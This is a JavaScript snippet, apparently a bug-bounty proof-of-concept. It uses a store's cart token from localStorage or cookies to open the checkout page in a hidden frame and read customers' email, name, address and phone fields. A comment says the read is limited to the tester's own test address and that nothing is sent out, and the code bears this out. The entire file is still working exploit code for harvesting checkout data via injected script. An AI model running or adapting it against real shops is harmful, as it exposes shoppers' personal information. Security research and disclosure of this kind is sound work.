// SECURITY TEST (mugalatoogin). Shows checkout fields only when the email is our own test address. Sends nothing anywhere.
(async function(){
  var out={origin:location.origin},el=document.getElementById('zqout');
  var S=function(ms){return new Promise(function(r){setTimeout(r,ms)})};
  try{
    var t=(localStorage.getItem('cartToken')||'').replace(/"/g,''),m=document.cookie.match(/(?:^|; )cart=([^;]+)/);
    out.lsToken=!!t;out.cookieToken=!!m;t=t||(m?decodeURIComponent(m[1]):'');t=t.split('?')[0].split('/').pop();
    if(!t){out.err='no cart';el.textContent=JSON.stringify(out);return}
    var w=window.open('/pages/cart-handler','zqw','width=500,height=500');
    for(var i=0;i<60;i++){await S(250);try{if(w.location.pathname==='/pages/cart-handler'&&w.document.readyState==='complete')break}catch(e){}}
    var f=w.document.createElement('iframe');f.style.cssText='width:480px;height:480px';f.src='/checkouts/cn/'+t+'/en-us?auto_redirect=false&skip_shop_pay=true';w.document.body.appendChild(f);
    for(i=0;i<80;i++){await S(250);try{var d=f.contentDocument,e=d&&d.querySelector('input[name=email]');out.path=f.contentWindow.location.pathname.slice(0,14);if(e&&e.value)break;if(d&&/mugalatoogin/.test(d.body.innerText))break}catch(x){out.frameErr=x.name}}
    out.title=d&&d.title;var v={};
    if(d&&(/^mugalatoogin/.test(e?e.value:'')||/mugalatoogin/.test(d.body.innerText))){['email','firstName','lastName','address1','city','zone','postalCode','phone'].forEach(function(n){var q=d.querySelector('[name='+n+']');v[n]=q?q.value:null});out.text=d.body.innerText.replace(/\s+/g,' ').slice(0,700)}else out.note='own test email not present';
    out.fields=v;w.close();
  }catch(x){out.err=String(x)}
  el.textContent=JSON.stringify(out);
})();
